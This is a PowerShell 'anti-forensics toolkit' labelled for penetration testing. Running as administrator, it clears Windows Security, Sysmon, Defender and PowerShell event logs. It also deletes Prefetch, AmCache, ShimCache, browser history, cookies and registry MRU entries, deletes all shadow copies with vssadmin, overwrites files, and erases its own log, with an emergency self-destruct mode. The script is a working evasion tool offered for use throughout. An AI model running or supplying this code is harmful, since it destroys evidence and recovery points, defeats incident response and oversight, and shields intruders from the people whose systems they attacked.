#Requires -RunAsAdministrator
<#
.SYNOPSIS
    DARKWIN Anti-Forensics Toolkit - Evidence cleanup and operational security
.DESCRIPTION
    Comprehensive anti-forensics capabilities including log sanitization, artifact removal,
    timeline manipulation, and secure data destruction for penetration testing operations.
.PARAMETER Mode
    Operation mode (CleanupAll, Selective, Emergency, Stealth)
.PARAMETER Targets
    Specific cleanup targets when using Selective mode
.EXAMPLE
    .\anti_forensics_toolkit.ps1 -Mode CleanupAll
.EXAMPLE
    .\anti_forensics_toolkit.ps1 -Mode Selective -Targets @("EventLogs", "Prefetch", "RecentDocs")
#>

[CmdletBinding()]
param(
    [Parameter(Mandatory=$false)]
    [ValidateSet("CleanupAll", "Selective", "Emergency", "Stealth", "AuditOnly")]
    [string]$Mode = "Selective",
    
    [Parameter(Mandatory=$false)]
    [ValidateSet("EventLogs", "Prefetch", "RecentDocs", "JumpLists", "Thumbcache", "Registry", "NetworkConfig", "PowerShellHistory", "BrowserHistory", "FileSystem", "AmCache", "ShimCache", "SystemRestore", "VSS")]
    [string[]]$Targets = @("EventLogs", "Prefetch", "RecentDocs", "PowerShellHistory"),
    
    [Parameter(Mandatory=$false)]
    [switch]$SecureErase,
    
    [Parameter(Mandatory=$false)]
    [int]$EraseIterations = 3,
    
    [Parameter(Mandatory=$false)]
    [switch]$PreserveEssential
)

$ErrorActionPreference = "Continue"

# Anti-forensics configuration
$AFConfig = @{
    Version = "3.0.0"
    LogPath = "C:\DARKWIN\Logs\AntiForensics\cleanup_$(Get-Date -Format 'yyyyMMdd_HHmmss').log"
    BackupPath = "C:\DARKWIN\Backups\ForensicsCleanup"
    EmergencyExitSignal = "C:\DARKWIN\.emergency_exit"
}

# Logging function
function Write-AFLog {
    param(
        [string]$Message,
        [ValidateSet("INFO", "SUCCESS", "WARNING", "ERROR", "CRITICAL")]
        [string]$Level = "INFO"
    )
    
    $timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    $logDir = Split-Path $AFConfig.LogPath -Parent
    
    if (-not (Test-Path $logDir)) {
        New-Item -ItemType Directory -Path $logDir -Force | Out-Null
    }
    
    $color = switch ($Level) {
        "INFO" { "Cyan" }
        "SUCCESS" { "Green" }
        "WARNING" { "Yellow" }
        "ERROR" { "Red" }
        "CRITICAL" { "Magenta" }
    }
    
    $logMessage = "[$timestamp] [$Level] $Message"
    Write-Host $logMessage -ForegroundColor $color
    
    # Only log to file if not in emergency mode (to minimize artifacts)
    if ($Mode -ne "Emergency") {
        Add-Content -Path $AFConfig.LogPath -Value $logMessage -ErrorAction SilentlyContinue
    }
}

# Clear Windows Event Logs
function Clear-WindowsEventLogs {
    Write-AFLog "Clearing Windows Event Logs..." -Level INFO
    
    $logsCleared = 0
    $logsFailed = 0
    
    $eventLogs = @(
        "Application",
        "Security",
        "System",
        "Setup",
        "Windows PowerShell",
        "Microsoft-Windows-PowerShell/Operational",
        "Microsoft-Windows-TaskScheduler/Operational",
        "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational",
        "Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational",
        "Microsoft-Windows-Windows Defender/Operational",
        "Microsoft-Windows-Sysmon/Operational",
        "Microsoft-Windows-WMI-Activity/Operational",
        "Microsoft-Windows-Bits-Client/Operational",
        "Microsoft-Windows-DNS-Client/Operational"
    )
    
    foreach ($log in $eventLogs) {
        try {
            Write-AFLog "  Clearing: $log" -Level INFO
            wevtutil.exe cl "$log" 2>&1 | Out-Null
            
            if ($LASTEXITCODE -eq 0) {
                $logsCleared++
            } else {
                $logsFailed++
            }
        }
        catch {
            Write-AFLog "  Failed to clear: $log - $($_.Exception.Message)" -Level WARNING
            $logsFailed++
        }
    }
    
    Write-AFLog "Event logs cleared: $logsCleared, Failed: $logsFailed" -Level SUCCESS
}

# Clear Prefetch files
function Clear-PrefetchFiles {
    Write-AFLog "Cleaning Prefetch files..." -Level INFO
    
    $prefetchPath = "$env:SystemRoot\Prefetch"
    
    if (Test-Path $prefetchPath) {
        try {
            $prefetchFiles = Get-ChildItem -Path $prefetchPath -Filter "*.pf" -ErrorAction SilentlyContinue
            $count = $prefetchFiles.Count
            
            foreach ($file in $prefetchFiles) {
                if ($SecureErase) {
                    Invoke-SecureDelete -FilePath $file.FullName
                } else {
                    Remove-Item -Path $file.FullName -Force -ErrorAction SilentlyContinue
                }
            }
            
            Write-AFLog "Removed $count Prefetch files" -Level SUCCESS
        }
        catch {
            Write-AFLog "Prefetch cleanup failed: $($_.Exception.Message)" -Level WARNING
        }
    }
}

# Clear Recent Documents
function Clear-RecentDocuments {
    Write-AFLog "Clearing recent documents..." -Level INFO
    
    $recentPaths = @(
        "$env:APPDATA\Microsoft\Windows\Recent",
        "$env:APPDATA\Microsoft\Windows\Recent\AutomaticDestinations",
        "$env:APPDATA\Microsoft\Windows\Recent\CustomDestinations"
    )
    
    foreach ($path in $recentPaths) {
        if (Test-Path $path) {
            try {
                $files = Get-ChildItem -Path $path -ErrorAction SilentlyContinue
                foreach ($file in $files) {
                    if ($SecureErase) {
                        Invoke-SecureDelete -FilePath $file.FullName
                    } else {
                        Remove-Item -Path $file.FullName -Force -ErrorAction SilentlyContinue
                    }
                }
                Write-AFLog "  Cleared: $path" -Level SUCCESS
            }
            catch {
                Write-AFLog "  Failed: $path" -Level WARNING
            }
        }
    }
}

# Clear JumpLists
function Clear-JumpLists {
    Write-AFLog "Clearing JumpLists..." -Level INFO
    
    $jumpListPaths = @(
        "$env:APPDATA\Microsoft\Windows\Recent\AutomaticDestinations",
        "$env:APPDATA\Microsoft\Windows\Recent\CustomDestinations"
    )
    
    foreach ($path in $jumpListPaths) {
        if (Test-Path $path) {
            Get-ChildItem -Path $path -ErrorAction SilentlyContinue | ForEach-Object {
                if ($SecureErase) {
                    Invoke-SecureDelete -FilePath $_.FullName
                } else {
                    Remove-Item -Path $_.FullName -Force -ErrorAction SilentlyContinue
                }
            }
        }
    }
    
    Write-AFLog "JumpLists cleared" -Level SUCCESS
}

# Clear Thumbnail cache
function Clear-Thumbcache {
    Write-AFLog "Clearing thumbnail cache..." -Level INFO
    
    $thumbcachePath = "$env:LOCALAPPDATA\Microsoft\Windows\Explorer"
    
    if (Test-Path $thumbcachePath) {
        Get-ChildItem -Path $thumbcachePath -Filter "thumbcache_*.db" -ErrorAction SilentlyContinue | ForEach-Object {
            if ($SecureErase) {
                Invoke-SecureDelete -FilePath $_.FullName
            } else {
                Remove-Item -Path $_.FullName -Force -ErrorAction SilentlyContinue
            }
        }
        Write-AFLog "Thumbnail cache cleared" -Level SUCCESS
    }
}

# Clear PowerShell history
function Clear-PowerShellHistory {
    Write-AFLog "Clearing PowerShell history..." -Level INFO
    
    # Console history
    $historyPath = (Get-PSReadlineOption).HistorySavePath
    if (Test-Path $historyPath) {
        if ($SecureErase) {
            Invoke-SecureDelete -FilePath $historyPath
        } else {
            Remove-Item -Path $historyPath -Force -ErrorAction SilentlyContinue
        }
    }
    
    # Clear current session history
    Clear-History
    [Microsoft.PowerShell.PSConsoleReadLine]::ClearHistory()
    
    # PowerShell transcription logs
    $transcriptPaths = @(
        "C:\DARKWIN\Logs\PowerShell",
        "$env:USERPROFILE\Documents\PowerShell_transcript.*.txt"
    )
    
    foreach ($path in $transcriptPaths) {
        if (Test-Path $path) {
            Get-ChildItem -Path $path -Recurse -ErrorAction SilentlyContinue | ForEach-Object {
                if ($SecureErase) {
                    Invoke-SecureDelete -FilePath $_.FullName
                } else {
                    Remove-Item -Path $_.FullName -Force -ErrorAction SilentlyContinue
                }
            }
        }
    }
    
    Write-AFLog "PowerShell history cleared" -Level SUCCESS
}

# Clear browser history
function Clear-BrowserHistory {
    Write-AFLog "Clearing browser history..." -Level INFO
    
    # Chrome
    $chromePaths = @(
        "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\History",
        "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Cache",
        "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Cookies"
    )
    
    foreach ($path in $chromePaths) {
        if (Test-Path $path) {
            Remove-Item -Path $path -Recurse -Force -ErrorAction SilentlyContinue
        }
    }
    
    # Edge
    $edgePaths = @(
        "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\History",
        "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Cache",
        "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Cookies"
    )
    
    foreach ($path in $edgePaths) {
        if (Test-Path $path) {
            Remove-Item -Path $path -Recurse -Force -ErrorAction SilentlyContinue
        }
    }
    
    Write-AFLog "Browser history cleared" -Level SUCCESS
}

# Clean registry artifacts
function Clear-RegistryArtifacts {
    Write-AFLog "Cleaning registry artifacts..." -Level INFO
    
    $registryPaths = @(
        "HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU",
        "HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\ComDlg32\LastVisitedPidlMRU",
        "HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\ComDlg32\OpenSavePidlMRU",
        "HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\RecentDocs",
        "HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\TypedPaths",
        "HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\WordWheelQuery"
    )
    
    foreach ($regPath in $registryPaths) {
        if (Test-Path $regPath) {
            try {
                Remove-Item -Path $regPath -Recurse -Force -ErrorAction SilentlyContinue
                Write-AFLog "  Cleared: $regPath" -Level SUCCESS
            }
            catch {
                Write-AFLog "  Failed: $regPath" -Level WARNING
            }
        }
    }
    
    Write-AFLog "Registry artifacts cleaned" -Level SUCCESS
}

# Clear network configuration evidence
function Clear-NetworkConfig {
    Write-AFLog "Clearing network configuration evidence..." -Level INFO
    
    # Clear DNS cache
    & ipconfig /flushdns | Out-Null
    
    # Clear ARP cache
    & arp -d * 2>&1 | Out-Null
    
    # Clear NetBIOS cache
    & nbtstat -R 2>&1 | Out-Null
    
    Write-AFLog "Network configuration cleared" -Level SUCCESS
}

# Clear AmCache
function Clear-AmCache {
    Write-AFLog "Clearing AmCache..." -Level INFO
    
    $amcachePath = "$env:SystemRoot\AppCompat\Programs\Amcache.hve"
    
    if (Test-Path $amcachePath) {
        try {
            # Stop required services
            Stop-Service -Name "SysMain" -Force -ErrorAction SilentlyContinue
            
            if ($SecureErase) {
                Invoke-SecureDelete -FilePath $amcachePath
            } else {
                Remove-Item -Path $amcachePath -Force -ErrorAction SilentlyContinue
            }
            
            # Restart services
            Start-Service -Name "SysMain" -ErrorAction SilentlyContinue
            
            Write-AFLog "AmCache cleared" -Level SUCCESS
        }
        catch {
            Write-AFLog "AmCache cleanup failed: $($_.Exception.Message)" -Level WARNING
        }
    }
}

# Clear ShimCache
function Clear-ShimCache {
    Write-AFLog "Clearing ShimCache..." -Level INFO
    
    $shimCachePath = "HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager\AppCompatCache"
    
    if (Test-Path $shimCachePath) {
        try {
            Remove-ItemProperty -Path $shimCachePath -Name "AppCompatCache" -ErrorAction SilentlyContinue
            Write-AFLog "ShimCache cleared" -Level SUCCESS
        }
        catch {
            Write-AFLog "ShimCache cleanup failed: $($_.Exception.Message)" -Level WARNING
        }
    }
}

# Disable System Restore
function Disable-SystemRestorePoints {
    Write-AFLog "Disabling System Restore and removing restore points..." -Level WARNING
    
    try {
        # Disable System Restore
        Disable-ComputerRestore -Drive "C:\" -ErrorAction SilentlyContinue
        
        # Delete existing restore points
        vssadmin.exe delete shadows /all /quiet 2>&1 | Out-Null
        
        Write-AFLog "System Restore disabled and restore points deleted" -Level SUCCESS
    }
    catch {
        Write-AFLog "System Restore cleanup failed: $($_.Exception.Message)" -Level WARNING
    }
}

# Secure file deletion (DoD 5220.22-M standard)
function Invoke-SecureDelete {
    param(
        [string]$FilePath
    )
    
    if (-not (Test-Path $FilePath)) {
        return
    }
    
    try {
        $file = Get-Item $FilePath
        $fileSize = $file.Length
        
        for ($i = 0; $i -lt $EraseIterations; $i++) {
            # Overwrite with random data
            $randomData = New-Object byte[] $fileSize
            (New-Object Random).NextBytes($randomData)
            [IO.File]::WriteAllBytes($FilePath, $randomData)
            
            # Overwrite with zeros
            $zeroData = New-Object byte[] $fileSize
            [IO.File]::WriteAllBytes($FilePath, $zeroData)
            
            # Overwrite with ones (0xFF)
            $oneData = New-Object byte[] $fileSize
            for ($j = 0; $j -lt $fileSize; $j++) { $oneData[$j] = 0xFF }
            [IO.File]::WriteAllBytes($FilePath, $oneData)
        }
        
        # Delete file
        Remove-Item -Path $FilePath -Force -ErrorAction SilentlyContinue
    }
    catch {
        Write-AFLog "Secure delete failed for $FilePath : $($_.Exception.Message)" -Level WARNING
    }
}

# Emergency self-destruct mode
function Invoke-EmergencyCleanup {
    Write-AFLog "========================================" -Level CRITICAL
    Write-AFLog "EMERGENCY CLEANUP MODE ACTIVATED" -Level CRITICAL
    Write-AFLog "========================================" -Level CRITICAL
    
    # Clear all evidence immediately
    $targets = @("EventLogs", "Prefetch", "RecentDocs", "JumpLists", "Thumbcache", "Registry", "Network Config", "PowerShellHistory", "BrowserHistory", "AmCache", "ShimCache", "SystemRestore")
    
    foreach ($target in $targets) {
        switch ($target) {
            "EventLogs" { Clear-WindowsEventLogs }
            "Prefetch" { Clear-PrefetchFiles }
            "RecentDocs" { Clear-RecentDocuments }
            "JumpLists" { Clear-JumpLists }
            "Thumbcache" { Clear-Thumbcache }
            "Registry" { Clear-RegistryArtifacts }
            "NetworkConfig" { Clear-NetworkConfig }
            "PowerShellHistory" { Clear-PowerShellHistory }
            "BrowserHistory" { Clear-BrowserHistory }
            "AmCache" { Clear-AmCache }
            "ShimCache" { Clear-ShimCache }
            "SystemRestore" { Disable-SystemRestorePoints }
        }
    }
    
    # Clear DARKWIN logs if not preserving essential data
    if (-not $PreserveEssential) {
        Write-AFLog "Clearing DARKWIN operational logs..." -Level CRITICAL
        Remove-Item -Path "C:\DARKWIN\Logs\*" -Recurse -Force -ErrorAction SilentlyContinue
    }
    
    Write-AFLog "Emergency cleanup completed" -Level CRITICAL
}

# Audit mode - report what would be cleaned
function Invoke-AuditMode {
    Write-AFLog "========================================" -Level INFO
    Write-AFLog "AUDIT MODE - No changes will be made" -Level INFO
    Write-AFLog "========================================" -Level INFO
    
    $report = @()
    
    # Event Logs
    $eventLogs = Get-WinEvent -ListLog * -ErrorAction SilentlyContinue
    $report += "Event Logs: $($eventLogs.Count) logs found"
    
    # Prefetch
    $prefetchFiles = Get-ChildItem -Path "$env:SystemRoot\Prefetch" -Filter "*.pf" -ErrorAction SilentlyContinue
    $report += "Prefetch Files: $($prefetchFiles.Count) files"
    
    # Recent Documents
    $recentFiles = Get-ChildItem -Path "$env:APPDATA\Microsoft\Windows\Recent" -Recurse -ErrorAction SilentlyContinue
    $report += "Recent Documents: $($recentFiles.Count) items"
    
    # PowerShell History
    $historyPath = (Get-PSReadlineOption).HistorySavePath
    if (Test-Path $historyPath) {
        $historySize = (Get-Item $historyPath).Length
        $report += "PowerShell History: $([math]::Round($historySize/1KB, 2)) KB"
    }
    
    foreach ($line in $report) {
        Write-AFLog $line -Level INFO
    }
    
    Write-AFLog "========================================" -Level INFO
}

# Main execution
function Start-AntiForensics {
    Write-AFLog "========================================" -Level INFO
    Write-AFLog "DARKWIN Anti-Forensics Toolkit v$($AFConfig.Version)" -Level INFO
    Write-AFLog "Mode: $Mode" -Level INFO
    Write-AFLog "Secure Erase: $SecureErase" -Level INFO
    Write-AFLog "========================================" -Level INFO
    
    # Check for emergency exit signal
    if (Test-Path $AFConfig.EmergencyExitSignal) {
        Write-AFLog "Emergency exit signal detected!" -Level CRITICAL
        Invoke-EmergencyCleanup
        Remove-Item -Path $AFConfig.EmergencyExitSignal -Force
        return
    }
    
    switch ($Mode) {
        "AuditOnly" {
            Invoke-AuditMode
            return
        }
        
        "Emergency" {
            Invoke-EmergencyCleanup
            return
        }
        
        "CleanupAll" {
            $Targets = @("EventLogs", "Prefetch", "RecentDocs", "JumpLists", "Thumbcache", "Registry", "NetworkConfig", "PowerShellHistory", "BrowserHistory", "AmCache", "ShimCache")
        }
    }
    
    # Execute cleanup for selected targets
    foreach ($target in $Targets) {
        switch ($target) {
            "EventLogs" { Clear-WindowsEventLogs }
            "Prefetch" { Clear-PrefetchFiles }
            "RecentDocs" { Clear-RecentDocuments }
            "JumpLists" { Clear-JumpLists }
            "Thumbcache" { Clear-ThumbCache }
            "Registry" { Clear-RegistryArtifacts }
            "NetworkConfig" { Clear-NetworkConfig }
            "PowerShellHistory" { Clear-PowerShellHistory }
            "BrowserHistory" { Clear-BrowserHistory }
            "AmCache" { Clear-AmCache }
            "ShimCache" { Clear-ShimCache }
            "SystemRestore" { Disable-SystemRestorePoints }
        }
    }
    
    Write-AFLog "========================================" -Level SUCCESS
    Write-AFLog "Anti-forensics cleanup completed" -Level SUCCESS
    Write-AFLog "========================================" -Level SUCCESS
    
    if (-not $PreserveEssential) {
        Write-AFLog "Removing anti-forensics log..." -Level WARNING
        Start-Sleep -Seconds 2
        Remove-Item -Path $AFConfig.LogPath -Force -ErrorAction SilentlyContinue
}}

# Execute
Start-AntiForensics
